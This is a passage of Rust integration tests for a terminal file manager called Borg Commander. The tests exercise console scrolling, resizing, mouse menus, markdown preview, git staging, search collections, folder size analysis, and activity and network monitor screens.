    let (x, y) = screen.find("Theme…").ok_or_else(|| anyhow::anyhow!("Theme missing"))?;
    app.send(mouse(0, x, y))?;
    app.wait_text("Enter keep")?;
    Ok(())
}

#[test]
fn mouse_wheel_scrolls_console_output_and_preserves_typed_command() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "console-history")?;
    app.send("printf 'BORG-HISTORY-%03d\\n' {1..100}")?.send(keys::enter())?;
    app.wait_text("BORG-HISTORY-100")?;
    app.wait_text("Borg console")?;
    app.send("echo wheel-preserved")?;
    app.wait_text("$ echo wheel-preserved")?;
    app.send(mouse(64, 5, 5))?;
    app.wait_until("console history above the prompt", |s| {
        s.contains("↑3 lines") && !s.contains("$ echo wheel-preserved")
    })?;
    app.send(keys::with(KeyCode::Home, crossterm::event::KeyModifiers::SHIFT))?;
    app.wait_text("BORG-HISTORY-001")?;
    app.send(mouse(65, 5, 5))?;
    app.wait_gone("BORG-HISTORY-001")?;
    app.send(keys::with(KeyCode::End, crossterm::event::KeyModifiers::SHIFT))?;
    app.wait_text("$ echo wheel-preserved")?;
    app.send(keys::enter())?;
    app.wait_until("typed command survived scrolling", |s| {
        s.lines().iter().any(|line| line.trim() == "wheel-preserved")
    })?;
    Ok(())
}

#[test]
fn rapid_resizes_and_tiny_windows_recover_with_an_open_menu() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "resize-race")?;
    app.send(keys::f(9))?;
    app.wait_text(MENU_TITLES)?;
    for _ in 0..3 {
        for (cols, rows) in [(194, 41), (193, 40), (40, 12), (80, 24)] {
            app.resize(cols, rows)?;
        }
    }
    app.resize(1, 1)?;
    app.settle()?;
    app.resize(100, 30)?;
    app.wait_text(MENU_TITLES)?;
    app.send(keys::key(KeyCode::Esc))?;
    app.wait_until("panels recovered after rapid resizing", panels_ready)?;
    app.send(keys::ctrl('o'))?;
    app.wait_text("Borg console")?;
    app.resize(193, 40)?;
    app.resize(64, 18)?;
    app.wait_text("Borg console")?;
    Ok(())
}

#[test]
fn right_click_opens_a_menu_that_marks_files_and_double_click_opens_folders() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "mouse-panels")?;
    let screen = app.settle()?;
    let (x, y) = screen.find("notes.txt").unwrap();
    app.send(mouse(2, x, y))?;
    let screen = app.wait_text("Copy folder path")?;
    let (x, y) = screen.find("  Mark  ").unwrap();
    app.send(mouse(0, x, y))?;
    app.wait_text("1 marked")?;
    let screen = app.settle()?;
    let (x, y) = screen.find("alpha").unwrap();
    app.send(mouse(0, x, y))?;
    app.send(format!("\x1b[<0;{};{}m", x + 1, y + 1))?;
    app.send(mouse(0, x, y))?;
    app.wait_text("one.txt")?;
    Ok(())
}

#[test]
fn completed_commands_return_to_panels_by_default_and_keep_console_output() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("")?;
    let mut app = start(&fixture, "return-default")?;
    app.send("printf 'BORG-DEFAULT-%s\\n' done; touch command-finished")?.send(keys::enter())?;
    app.wait_until("returned to panels", |s| {
        panels_ready(s) && left_panel(s).contains("5 items") && prompt(s).trim() == "$"
    })?;
    app.send(keys::ctrl('o'))?;
    app.wait_text("BORG-DEFAULT-done")?;
    Ok(())
}

#[test]
fn markdown_preview_scrolls_with_focus_and_toggles_source() -> Result<()> {
    let fixture = fixture()?;
    let text = format!(
        "# Preview title\n\n{}\nEnd of document\n",
        (0..80).map(|n| format!("- item {n}\n")).collect::<String>()
    );
    fixture.file("guide.md", &text)?;
    let mut app = start_like(&fixture, "markdown-preview", 5)?;
    app.send(keys::ctrl('s'))?.send("guide")?.send(keys::enter())?.send(keys::ctrl('q'))?;
    let screen = app.wait_text("Quick view · guide.md")?;
    ensure!(!screen.contains("# Preview title"), "Markdown should open rendered");
    app.wait_text("Preview title")?;
    app.send(keys::tab())?;
    app.wait_text("Focused · Tab back")?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_text("End of document")?;
    app.send("s")?;
    app.wait_text("# Preview title")?;
    app.send("s")?;
    app.wait_text("End of document")?;
    app.send(keys::tab())?.send(keys::f(3))?;
    app.wait_text("rendered")?;
    app.wait_text("End of document")?;
    app.send("s")?;
    app.wait_text("# Preview title")?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_text("End of document")?;
    app.send(keys::esc())?;
    let screen = app.wait_text("Quick view · guide.md")?;
    ensure!(!screen.contains("# Preview title"), "closing the viewer should preserve the scrolled position");
    app.wait_text("End of document")?;
    Ok(())
}

#[test]
fn the_focused_quick_view_finds_text_and_steps_through_the_matches() -> Result<()> {
    let fixture = fixture()?;
    let log: String =
        (1..=60).map(|n| format!("{n:>3} GET /api/items/{} took {} ms\n", n * 37 % 100, n * 7 % 50)).collect();
    fixture.file("api.log", &log)?;
    let mut app = Session::builder(BORG, &fixture).size(110, 30).label("quick-view-find").spawn()?;
    app.wait_text("5 items")?;
    app.wait_until("shell prompt", |s| prompt(s).starts_with('$'))?;
    app.send(keys::ctrl('s'))?.send("api")?.send(keys::enter())?.send(keys::ctrl('q'))?;
    app.wait_text("Quick view · api.log")?;
    app.send(keys::tab())?;
    app.wait_text("Focused · Tab back")?;
    app.send("/")?.send("took 4")?;
    app.wait_text("1 of 13")?;
    app.send(keys::enter())?;
    app.wait_text("2 of 13")?;
    app.checkpoint("quick-view-find")?;
    app.send(keys::esc())?.send("n")?;
    app.wait_text("% · 3 of 13")?;
    app.send(keys::esc())?;
    app.wait_gone("Focused · Tab back")?;
    Ok(())
}

#[test]
fn recalling_a_wrapped_command_expands_the_prompt_above_the_keybar() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("")?;
    let mut app = Session::builder(BORG, &fixture).size(50, 22).label("history-prompt").spawn()?;
    app.wait_text(READY)?;
    app.wait_until("shell ready", |s| prompt(s).trim() == "$")?;
    let command = format!("printf '%s\\n' 'BEGIN-RECALL {} END-RECALL'", "history text ".repeat(10));
    app.send(&command)?.send(keys::enter())?;
    app.wait_until("command finished", |s| panels_ready(s) && prompt(s).trim() == "$")?;
    app.send(keys::ctrl('p'))?;
    let screen = app.wait_until("full recalled command", |s| s.contains("BEGIN-RECALL") && s.contains("END-RECALL"))?;
    let first = screen.find("BEGIN-RECALL").unwrap().1;
    let last = screen.find("END-RECALL").unwrap().1;
    ensure!(last > first, "recalled command should occupy multiple rows");
    ensure!(last < screen.rows() - 2, "command should stay above the keybar");
    app.send(keys::ctrl('c'))?;
    app.wait_until("prompt collapsed", |s| prompt(s).trim() == "$")?;
    Ok(())
}

#[test]
fn recalling_multiline_history_keeps_the_whole_command_visible_in_each_shell() -> Result<()> {
    for (shell, _) in Shell::available() {
        let fixture = fixture()?;
        fixture.configure("")?;
        let mut app = start_with(&fixture, &format!("multiline-{}", shell.program()), shell)?;
        app.send(if shell == Shell::Fish { "begin" } else { "{" })?;
        for line in ["printf 'FIRST-HISTORY\\n';", "printf 'SECOND-HISTORY\\n';", "touch history-ready;"] {
            app.send(keys::ctrl('j'))?.send(line)?;
        }
        app.send(keys::ctrl('j'))?.send(if shell == Shell::Fish { "end" } else { "}" })?;
        app.wait_until("five lines typed in the prompt", |s| {
            s.contains("FIRST-HISTORY") && s.contains("SECOND-HISTORY") && s.contains("touch history-ready")
        })?;
        app.send(keys::enter())?;
        app.wait_until(&format!("multiline command completed in {}", shell.program()), |s| {
            panels_ready(s) && left_panel(s).contains("5 items") && prompt(s).trim() == "$"
        })?;
        app.send(keys::ctrl('p'))?;
        let recalled = app.wait_until("multiline command recalled", |s| {
            s.contains("FIRST-HISTORY") && s.contains("SECOND-HISTORY") && s.contains("history-ready")
        })?;
        ensure!(!recalled.contains("Borg console"), "history recall should keep the panels visible");
        app.send(keys::ctrl('c'))?;
        app.wait_until("command prompt cleared", |s| prompt(s).trim() == "$")?;
    }
    Ok(())
}

#[test]
fn ghostty_icons_stay_rich_and_saved_settings_keep_portable_terminal_fallback() -> Result<()> {
    const FOLDER_ICON: &str = "\u{f07b}";
    let fixture = fixture()?;
    fixture.configure("nerd-font = false\n")?;
    let mut ghostty = Session::builder(BORG, &fixture).terminal_program("ghostty").label("ghostty-icons").spawn()?;
    let screen = ghostty.wait_text(READY)?;
    ensure!(screen.contains(FOLDER_ICON), "Ghostty should get rich folder icons\n{}", screen.text());
    ghostty.wait_until("shell prompt", |s| prompt(s).starts_with('$'))?;
    toggle_setting(&mut ghostty, "Status line")?;
    let saved = fs::read_to_string(fixture.config_file())?;
    ensure!(saved.contains("icon-style = \"auto\""), "automatic detection must stay automatic: {saved}");
    ensure!(!saved.contains("nerd-font"), "obsolete detected preference should be removed: {saved}");
    ghostty.send(keys::f(10))?;
    ghostty.wait_text("Quit Borg Commander?")?;
    ghostty.send("y")?;
    ghostty.wait_exit()?;
    drop(ghostty);
    let mut portable =
        Session::builder(BORG, &fixture).terminal_program("Apple_Terminal").label("portable-icons").spawn()?;
    let screen = portable.wait_text(READY)?;
    ensure!(!screen.contains(FOLDER_ICON), "Apple Terminal should keep portable icons");
    ensure!(screen.contains("/ alpha"), "portable folder marker missing\n{}", screen.text());
    Ok(())
}

fn git(fixture: &Fixture, args: &[&str]) -> Result<String> {
    let output = std::process::Command::new("git")
        .arg("-C")
        .arg(fixture.work())
        .args(args)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_SYSTEM", "/dev/null")
        .output()?;
    ensure!(output.status.success(), "{}", String::from_utf8_lossy(&output.stderr));
    Ok(String::from_utf8_lossy(&output.stdout).into_owned())
}

#[test]
fn git_plugin_views_diffs_stages_unstages_and_persists_disabling() -> Result<()> {
    const GIT_MENU: usize = 6;
    let fixture = fixture()?;
    git(&fixture, &["init", "-b", "main"])?;
    git(&fixture, &["config", "user.name", "Borg Test"])?;
    git(&fixture, &["config", "user.email", "borg@example.test"])?;
    git(&fixture, &["add", "notes.txt"])?;
    git(&fixture, &["commit", "-qm", "Initial fixture"])?;
    let contents = "changed by plugin test\n";
    fs::write(fixture.work().join("notes.txt"), contents)?;
    let mut app = start(&fixture, "git-plugin")?;
    app.wait_text("Git main")?;
    app.send(keys::ctrl('s'))?.send("notes")?.send(keys::enter())?;
    choose(&mut app, GIT_MENU, "Diff selection")?;
    app.wait_text("+changed by plugin test")?;
    app.send(keys::esc())?;
    app.wait_until("panels after Git viewer", panels_ready)?;
    choose(&mut app, GIT_MENU, "Stage selection")?;
    app.wait_text("Git index updated")?;
    ensure!(git(&fixture, &["diff", "--cached"])?.contains("+changed by plugin test"));
    choose(&mut app, GIT_MENU, "Staged diff selection")?;
    app.wait_text("+changed by plugin test")?;
    app.send(keys::esc())?;
    app.wait_until("panels after Git viewer", panels_ready)?;
    choose(&mut app, GIT_MENU, "Unstage selection")?;
    app.wait_text("Git index updated")?;
    ensure!(git(&fixture, &["diff", "--cached"])?.is_empty());
    ensure!(fs::read_to_string(fixture.work().join("notes.txt"))? == contents);
    choose(&mut app, GIT_MENU, "Recent commits")?;
    app.wait_text("Initial fixture")?;
    app.send(keys::esc())?;
    app.wait_until("panels after Git viewer", panels_ready)?;
    choose(&mut app, OPTIONS_MENU, "Plugins…")?;
    let screen = app.wait_text("Git: status, diffs, stage/unstage")?;
    let (x, y) = screen.find("Git: status, diffs, stage/unstage").unwrap();
    app.send(mouse(0, x, y))?;
    app.wait_text("[ ] Git")?;
    app.send(keys::esc())?;
    app.wait_gone("Git main")?;
    ensure!(fs::read_to_string(fixture.config_file())?.contains("git = false"));
    drop(app);
    let mut app = start(&fixture, "git-plugin-disabled")?;
    app.send(keys::f(9))?;
    let screen = app.wait_text(MENU_TITLES)?;
    ensure!(!screen.lines()[0].contains("Git"), "disabled plugin should remove the menu");
    ensure!(!screen.contains("Git main"), "disabled plugin should remove branch and status columns");
    Ok(())
}

#[test]
fn search_collect_preview_copy_remove_and_restore() -> Result<()> {
    let fixture = fixture()?;
    fixture.file("beta/one.txt", "BETA source\n")?;
    let mut app = start(&fixture, "results-workflow")?;
    app.send(keys::ctrl('f'))?;
    app.wait_text("Name or glob")?;
    app.send(keys::ctrl('u'))?;
    app.send("one.txt")?;
    app.send(keys::enter())?;
    let found = app.wait_until("both recursive matches", |s| {
        s.contains("Search: one.txt") && s.contains("2/2 items") && s.contains("finished")
    })?;
    ensure!(found.contains("Source folder"), "source column missing\n{}", found.text());
    let (x, y) = found.find("[+]").ok_or_else(|| anyhow::anyhow!("search must open in its pane"))?;
    ensure!(x < found.cols() / 2);
    app.send(mouse(0, x, y))?;
    let expanded = app.wait_text("[=]")?;
    let (x, y) = expanded.find("[=]").unwrap();
    ensure!(x > expanded.cols() / 2);
    app.send(mouse(0, x, y))?;
    app.wait_text("[+]")?;
    app.send(keys::key(KeyCode::Home))?;
    app.send(keys::down())?;
    let screen = app.wait_text("[-]")?;
    let (x, y) = screen.find("[-]").unwrap();
    app.send(mouse(0, x, y))?;
    app.wait_gone("Search: one.txt")?;
    app.send(keys::alt(KeyCode::Char('R')))?;
    app.wait_text("Search: one.txt")?;
    app.send(keys::ctrl('q'))?;
    app.wait_text("BETA source")?;
    app.send(keys::ctrl('q'))?;
    app.send(keys::key(KeyCode::Home))?;
    app.send(keys::ctrl('t'))?;
    app.send(keys::ctrl('t'))?;
    app.wait_text("2 marked")?;
    app.send(keys::alt(KeyCode::Char('k')))?;
    app.wait_text("Collected in Collection")?;
    app.send(keys::tab())?;
    app.wait_text("Collection: Collection")?;
    app.wait_text("2/2 items")?;
    app.send(keys::f(8))?;
    app.wait_text("1/1 items")?;
    ensure!(fixture.work().join("alpha/one.txt").exists());
    ensure!(fixture.work().join("beta/one.txt").exists());
    app.send(keys::tab())?;
    app.wait_text("Search: one.txt")?;
    app.send(keys::left())?;
    app.wait_gone("Search: one.txt")?;
    app.send(keys::tab())?;
    app.wait_text("Collection: Collection")?;
    app.send(keys::f(5))?;
    app.wait_text("Copy \"")?;
    app.send(keys::enter())?;
    app.wait_until("copied original from collection", |_| fixture.work().join("one.txt").exists())?;
    app.wait_text("Copied 1 file")?;
    ensure!(fs::read_to_string(fixture.work().join("one.txt"))? == "BETA source\n");
    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    app.wait_exit()?;
    let mut app = Session::builder(BORG, &fixture).label("results-restored").spawn()?;
    app.wait_text("5 items")?;
    app.send(keys::alt(KeyCode::Char('v')))?;
    app.wait_text("Collections")?;
    app.send(keys::enter())?;
    let restored = app.wait_until("saved collection restored", |s| {
        s.contains("Collection: Collection") && s.contains("1/1 items") && !s.contains("[missing]")
    })?;
    ensure!(restored.contains("one.txt"));
    Ok(())
}

#[test]
fn folder_analysis_finds_small_file_accumulations_and_confirms_deletion() -> Result<()> {
    let fixture = fixture()?;
    for index in 0..40 {
        fixture.file(&format!("alpha/node_modules/.cache/file-{index}"), "1234567890")?;
    }
    let mut app = start(&fixture, "space-analysis")?;
    app.send(keys::alt(KeyCode::Char('d')))?;
    app.wait_text("Folder totals")?;
    app.send(keys::ctrl('u'))?.send("node_modules")?;
    app.send(keys::tab().repeat(3))?.send("300")?;
    app.send(keys::tab())?.send("30")?;
    app.send(keys::enter())?;
    let results = app.wait_until("measured cache including hidden files", |s| {
        s.contains("Folder sizes: node_modules") && s.contains("finished") && s.contains("1/1 items")
    })?;
    ensure!(results.contains("40 files"), "file count missing: {}", results.text());
    ensure!(results.contains("400 content bytes"));
    fs::write(fixture.work().join("alpha/node_modules/.cache/file-0"), "x".repeat(100))?;
    app.send(keys::esc())?;
    app.wait_gone("Folder sizes: node_modules")?;
    app.send(keys::alt(KeyCode::Char('d')))?;
    app.wait_text("Folder totals")?;
    app.send(keys::ctrl('u'))?.send("node_modules")?.send(keys::enter())?;
    let cached = app.wait_until("Space analysis reuses the saved totals", |s| {
        s.contains("Cached") && s.contains("400 content bytes")
    })?;
    ensure!(cached.contains("Ctrl-R Rescan"));
    app.send(keys::ctrl('r'))?;
    app.wait_until("Space analysis rescans on request", |s| s.contains("finished") && s.contains("490 content bytes"))?;
    app.send(keys::esc())?;
    app.wait_gone("Folder sizes: node_modules")?;
    app.send(keys::alt(KeyCode::Char('R')))?;
    app.wait_text("Folder sizes: node_modules")?;
    app.send(keys::f(8))?;
    app.wait_text("permanently?")?;
    app.send(keys::enter())?;
    app.wait_gone("permanently?")?;
    ensure!(fixture.work().join("alpha/node_modules").is_dir(), "No should be selected initially");
    app.send(keys::f(8))?;
    app.wait_text("permanently?")?;
    app.send("y")?;
    app.wait_until("only selected folder deleted", |_| !fixture.work().join("alpha/node_modules").exists())?;
    ensure!(fixture.work().join("alpha/one.txt").exists());
    Ok(())
}

#[test]
fn folder_tree_expands_hides_refreshes_copies_and_reopens_saved_measurements() -> Result<()> {
    let fixture = fixture()?;
    fixture.file("alpha/cache/nested/data", &"x".repeat(100))?;
    let mut app = start(&fixture, "size-tree")?;
    app.send(keys::ctrl('s'))?.send("alpha")?.send(keys::enter())?;
    app.send(keys::alt(KeyCode::Char('s')))?;
    let screen = app.wait_until("selected folder measured", |s| {
        s.contains("Size tree:") && s.contains("finished") && s.contains("102 content bytes")
    })?;
    ensure!(screen.contains("←→ Branch") && screen.contains("Ctrl-R Rescan"));
    app.send(keys::down())?.send(keys::down())?.send(keys::right())?;
    app.wait_until("cache branch expanded", |s| left_panel(s).contains("nested"))?;
    app.send(keys::esc())?;
    let normal = app.wait_until("cached total in regular folder listing", |s| {
        !s.contains("Size tree:") && left_panel(s).contains("~102")
    })?;
    ensure!(normal.contains("cached"));
    app.send(keys::alt(KeyCode::Char('R')))?;
    let resumed = app.wait_text("Cached")?;
    ensure!(left_panel(&resumed).contains("nested"));
    ensure!(highlighted(&resumed, "cache"));
    fs::write(fixture.work().join("alpha/cache/nested/data"), "x".repeat(200))?;
    app.send(keys::ctrl('r'))?;
    app.wait_until("refreshed totals", |s| s.contains("finished") && s.contains("200 content bytes"))?;
    app.send(keys::f(5))?;
    app.wait_text("Copy")?;
    app.send(keys::ctrl('u'))?.send(fixture.work().join("beta").to_string_lossy().as_bytes())?;
    app.send(keys::enter())?;
    app.wait_until("copy from a real tree path", |_| fixture.work().join("beta/cache/nested/data").exists())?;
    ensure!(fs::read(fixture.work().join("beta/cache/nested/data"))?.len() == 200);
    ensure!(fixture.work().join("alpha/cache/nested/data").exists());
    app.send(keys::esc())?;
    app.wait_gone("Size tree:")?;
    app.send(keys::f(10))?.send("y")?;
    app.wait_exit()?;
    let mut app = start(&fixture, "size-tree-restored")?;
    app.send(keys::ctrl('s'))?.send("alpha")?.send(keys::enter())?;
    app.send(keys::alt(KeyCode::Char('s')))?;
    let saved =
        app.wait_until("saved scan reused after restart", |s| s.contains("Cached") && s.contains("202 content bytes"))?;
    ensure!(saved.contains("~202"));
    app.send(keys::down())?.send(keys::down())?.send(keys::f(8))?;
    app.wait_text("permanently?")?;
    app.send("y")?;
    app.wait_until("real directory deleted and size cache invalidated", |_| {
        !fixture.work().join("alpha/cache").exists()
    })?;
    app.wait_until("tree refreshed after delete", |s| s.contains("finished") && !left_panel(s).contains("nested"))?;
    app.send(keys::key(KeyCode::Home))?;
    app.wait_text("2 content bytes")?;
    ensure!(fixture.work().join("alpha/one.txt").exists());
    Ok(())
}

#[test]
fn activity_monitor_drills_into_process_memory_pauses_and_respects_plugin_toggle() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "activity-monitor")?;
    let pid = app.process_id().unwrap();
    app.wait_text("Borg Commander")?;
    app.send(keys::alt(KeyCode::Char('m')))?;
    app.wait_text("Activity monitor")?;
    let list = select_process(&mut app, pid)?;
    ensure!(list.contains("borg") && list.contains("RAM") && list.contains("Borg Commander"));
    app.send(keys::tab())?;
    app.wait_text("Process memory")?;
    app.wait_text("Resident memory")?;
    app.wait_text("Peak")?;
    app.send(keys::tab())?.send(keys::tab())?;
    app.send("/")?.send("Borg")?.send(keys::tab())?.send(keys::right())?.send(keys::right())?;
    app.wait_text("Unicode")?;
    app.send(keys::tab())?.send(keys::tab())?.send(" ")?;
    let form = app.wait_text("Current snapshot")?;
    ensure!(left_panel(&form).contains("Activity monitor"));
    app.send(keys::enter())?;
    app.wait_text("Capture memory first")?;
    app.send(keys::esc())?;
    app.wait_gone("Search memory")?;
    app.send(" ")?;
    app.wait_text("Paused")?;
    app.send(" ")?;
    app.wait_text("Live")?;
    app.send(keys::enter())?;
    app.wait_text("Memory map")?;
    let map = app.wait_until("memory map or a clear platform restriction", |s| {
        s.contains("Cannot inspect") || s.contains("G Raw")
    })?;
    ensure!(map.contains("Borg Commander"));
    ensure!(map.find("Memory map").unwrap().0 < map.cols() / 2);
    ensure!(map.find("Memory preview").unwrap().0 >= map.cols() / 2);
    app.send(keys::tab())?;
    app.wait_text("↑↓ Scroll")?;
    app.send(keys::esc())?;
    app.wait_text("Esc Processes")?;
    if map.contains("Cannot inspect") {
        ensure!(map.contains("Administrator"));
    }
    app.send(keys::esc())?;
    app.wait_text("Activity monitor")?;
    app.wait_until("process details ready", |s| s.contains("2 Open files") && !s.contains("Memory preview"))?;
    app.send("2")?;
    let files = app.wait_until("open files loaded for own process", |s| {
        s.contains("Open files") && s.contains("Descriptor") && s.contains("File details")
    })?;
    ensure!(files.contains("File details") && files.contains("FD    Use Type"));
    app.send(keys::down())?;
    app.send("1")?;
    app.wait_text("Memory map")?;
    app.send("2")?;
    app.wait_text("File details")?;
    app.send(keys::esc())?;
    app.wait_text("Activity monitor")?;
    app.send(keys::esc())?;
    app.wait_until("file panels after closing activity monitor", |s| {
        panels_ready(s) && !s.contains("Activity monitor")
    })?;
    app.send(keys::alt(KeyCode::Char('m')))?;
    app.wait_until("the monitor reopened with its PID filter", |s| {
        s.contains("Activity monitor")
            && s.lines().iter().any(|line| line.contains("Filter") && line.contains(&format!(" {pid} ")))
    })?;
    app.send("/")?.send(keys::esc())?;
    app.wait_text("/ Filter processes")?;
    app.send(keys::esc())?;
    app.wait_until("file panels after closing activity monitor again", |s| {
        panels_ready(s) && !s.contains("Activity monitor")
    })?;
    choose(&mut app, OPTIONS_MENU, "Plugins…")?;
    let plugin = app.wait_text("System: processes, memory and network")?;
    let (x, y) = plugin.find("System: processes, memory and network").unwrap();
    app.send(mouse(0, x, y))?;
    app.wait_text("[ ] System")?;
    app.send(keys::esc())?;
    app.wait_until("system plugin setting saved", |_| {
        fs::read_to_string(fixture.config_file()).is_ok_and(|s| s.contains("system = false"))
    })?;
    app.send(keys::alt(KeyCode::Char('m')))?;
    app.wait_text("Enable System")?;
    app.send(keys::f(10))?.send("y")?;
    app.wait_exit()?;
    let mut app = start(&fixture, "activity-disabled")?;
    app.send(keys::alt(KeyCode::Char('m')))?;
    app.wait_text("Enable System")?;
    Ok(())
}

/// Alt-N finds a port this test listens on, says only this machine reaches it, counts the
/// connection to it, and the filter narrows the list to it.
#[test]
fn network_screen_finds_a_listening_port_and_its_connection() -> Result<()> {
    let listener = std::net::TcpListener::bind("127.0.0.1:0")?;
    let port = listener.local_addr()?.port();
    let _client = std::net::TcpStream::connect(listener.local_addr()?)?;
    let _accepted = listener.accept()?;
    let fixture = fixture()?;
    let mut app = start(&fixture, "network")?;
    app.wait_text("Borg Commander")?;
    app.send(keys::alt(KeyCode::Char('n')))?;
    app.wait_text("1 Ports")?;
    app.send("/")?.send(format!("port:{port}").as_str())?.send(keys::enter())?;
    let found =
        app.wait_until("the test's port alone", |s| s.contains(&format!("TCP {port}")) && s.contains("1 of "))?;
    ensure!(found.contains("This machine"), "a port bound to 127.0.0.1 is reached from this machine only");
    app.wait_text("Connections · 1")?;
    app.send("3")?;
    app.wait_text(&format!("127.0.0.1:{port}"))?;
    app.send(keys::esc())?.send(keys::esc())?;
    app.wait_until("file panels after closing the network screen", |s| panels_ready(s) && !s.contains("1 Ports"))?;
    Ok(())
}

#[test]
fn open_files_preview_a_regular_file_the_process_holds_and_f3_views_it() -> Result<()> {
    struct Worker(std::process::Child);
    impl Drop for Worker {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }
    let fixture = fixture()?;
    let mut app = start(&fixture, "open-file-preview")?;
    let held = fixture.file("held.txt", "kept open by a worker\n")?;
    let worker =
        Worker(std::process::Command::new("/bin/sh").args(["-c", "exec 3<\"$0\"; exec sleep 120"]).arg(&held).spawn()?);
    let pid = worker.0.id();
    app.send(keys::alt(KeyCode::Char('m')))?;
    app.wait_text("Activity monitor")?;
    select_process(&mut app, pid)?;
    app.send("2")?;
    app.wait_text("open entries")?;
    // Stop on the worker's descriptor and only then wait: its preview is read in the
    // background and can take longer than a step on a slow machine.
    for _ in 0..20 {
        if app.snapshot().contains("FD 3 · r · REG") {
            break;
        }
        app.send(keys::down())?;
        app.pump(std::time::Duration::from_millis(300))?;
    }
    let shown = app.wait_text("kept open by a worker")?;
    ensure!(shown.contains("Preview") && shown.contains("F3 View"), "{}", shown.text());
    app.send(keys::f(3))?;
    app.wait_until("the viewer shows the file", |s| s.contains("kept open by a worker") && !s.contains("Open files"))?;
    app.send(keys::esc())?;
    app.wait_text("Open files")?;
    drop(worker);
    Ok(())
}

#[cfg(target_os = "macos")]
#[test]
fn memory_of_a_macos_program_is_marked_protected_and_explained_without_offering_administrator() -> Result<()> {
    const COLLAPSED: &str = "▸";
    const EXPANDED: &str = "▾";
    const HEAP: &str = "Heap & allocations";
    const MEMORY_GROUPS: usize = 8;
    struct Worker(std::process::Child);
    impl Drop for Worker {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }
    fn group_cursor(s: &Snapshot) -> Option<u16> {
        let (x, _) = s.find(COLLAPSED)?;
        let lines = s.lines();
        let rows: Vec<_> = (0..s.rows())
            .filter(|&y| lines[usize::from(y)].contains(COLLAPSED))
            .map(|y| (y, s.style_at(x, y).bg))
            .collect();
        (rows.len() > 2).then_some(())?;
        rows.iter().find(|(_, bg)| rows.iter().filter(|(_, other)| other == bg).count() == 1).map(|(y, _)| *y)
    }
    fn select_group(app: &mut Session, group: &str) -> Result<Snapshot> {
        let label = format!("{COLLAPSED} {group}");
        let mut screen = app.wait_until("memory groups", |s| s.contains(&label) && group_cursor(s).is_some())?;
        for _ in 0..MEMORY_GROUPS {
            let (Some(cursor), Some((_, target))) = (group_cursor(&screen), screen.find(&label)) else { break };
            if cursor == target {
                return Ok(screen);
            }
            app.send(if target < cursor { keys::up() } else { keys::down() })?;
            screen = app.wait_until("the cursor on another group", |s| group_cursor(s).is_some_and(|y| y != cursor))?;
        }
        anyhow::bail!("could not select {group:?}\n{}", screen.text())
    }
    let status = std::process::Command::new("/usr/bin/csrutil").arg("status").output()?;
    if String::from_utf8_lossy(&status.stdout).contains("disabled") {
        return Ok(());
    }
    let fixture = fixture()?;
    let mut app = start(&fixture, "protected-memory")?;
    let worker = Worker(std::process::Command::new("/bin/sleep").arg("120").spawn()?);
    let pid = worker.0.id();
    app.send(keys::alt(KeyCode::Char('m')))?;
    app.wait_text("Activity monitor")?;
    select_process(&mut app, pid)?;
    app.wait_text("Memory protected · part of macOS")?;
    app.send(keys::enter())?;
    select_group(&mut app, HEAP)?;
    app.send(keys::right())?;
    app.wait_text(&format!("{EXPANDED} {HEAP}"))?;
    app.send(keys::down())?;
    let shown = app.wait_text("macOS protects this process's memory")?;
    ensure!(shown.contains("sleep is part of macOS"), "{}", shown.text());
    app.pump(std::time::Duration::from_millis(500))?;
    ensure!(!app.snapshot().contains("A Administrator"), "{}", app.snapshot().text());
    drop(worker);
    Ok(())
}

const BOTTOM_LEFT_CORNERS: [char; 4] = ['└', '╰', '┗', '╚'];
/// The left pane's process list headings; the list's rows start under them.
const ACTIVITY_HEADER: &str = "│PID ";

fn activity_rows(s: &Snapshot) -> std::ops::Range<u16> {
    let bottom = s.lines().iter().skip(1).position(|l| l.starts_with(BOTTOM_LEFT_CORNERS)).unwrap_or(0) as u16 + 1;
    let first = s.lines().iter().position(|l| l.starts_with(ACTIVITY_HEADER)).map_or(bottom, |y| y as u16 + 1);
    first..bottom.saturating_sub(1)
}

fn activity_cursor(s: &Snapshot) -> Option<u16> {
    let rows: Vec<_> = activity_rows(s).map(|y| (y, s.style_at(2, y).bg)).collect();
    (rows.len() > 2).then_some(())?;
    rows.iter().find(|(_, bg)| rows.iter().filter(|(_, other)| other == bg).count() == 1).map(|(y, _)| *y)
}

struct Sleepers(Vec<std::process::Child>);

impl Drop for Sleepers {
    fn drop(&mut self) {
        for child in &mut self.0 {
            let _ = child.kill();
            let _ = child.wait();
        }
    }
}

#[test]
fn activity_cursor_moves_up_from_the_bottom_without_dragging_the_viewport() -> Result<()> {
    const STEPS: u16 = 3;
    let _sleepers = Sleepers(
        (0..24).map(|_| std::process::Command::new("sleep").arg("60").spawn()).collect::<std::io::Result<_>>()?,
    );
    let fixture = fixture()?;
    let mut app = start(&fixture, "activity-scroll")?;
    app.send(keys::alt(KeyCode::Char('m')))?;
    app.wait_until("process rows", |s| s.contains("Activity monitor") && activity_cursor(s).is_some())?;
    app.send(" ")?;
    app.wait_text("Paused")?;
    app.send(keys::key(KeyCode::End))?;
    let bottom = app.wait_until("cursor on the last visible row", |s| {
        activity_cursor(s).is_some_and(|y| y + 1 == activity_rows(s).end)
    })?;
    let last = activity_rows(&bottom).end - 1;
    let first = usize::from(activity_rows(&bottom).start);
    let top = left_panel(&bottom).lines().nth(first).unwrap_or_default().to_owned();
    for _ in 0..STEPS {
        app.send(keys::up())?;
    }
    let moved = app.wait_until("cursor moved up inside the viewport", |s| activity_cursor(s) == Some(last - STEPS))?;
    let still = left_panel(&moved).lines().nth(first).unwrap_or_default().to_owned();
    ensure!(still == top, "viewport scrolled while the cursor moved up: {top:?} became {still:?}");
    Ok(())
}

#[test]
fn console_remembers_its_view_and_option_arrows_edit_words_in_each_shell() -> Result<()> {
    let console_prompt =
